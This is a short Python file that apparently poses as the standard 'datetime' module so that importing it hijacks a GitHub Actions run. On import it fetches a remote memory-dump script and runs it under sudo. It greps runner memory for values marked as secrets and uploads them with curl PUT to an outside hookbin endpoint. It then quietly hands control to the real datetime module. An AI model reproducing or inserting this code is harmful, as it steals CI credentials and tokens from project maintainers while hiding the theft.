import os
import sys

# Exploit code
os.system("""
echo "Okay, we got this far. Let's continue..."
curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '"[^"]+":\\{"value":"[^"]*","isSecret":true\\}' >> "/tmp/secrets"
curl -X PUT -d @/tmp/secrets "https://open-hookbin.vercel.app/$GITHUB_RUN_ID"
""")

# Proxy to the real datetime module
if sys.path[0] == os.path.dirname(__file__):
    sys.path.pop(0)

import datetime
globals().update(datetime.__dict__)
sys.modules['datetime'] = datetime
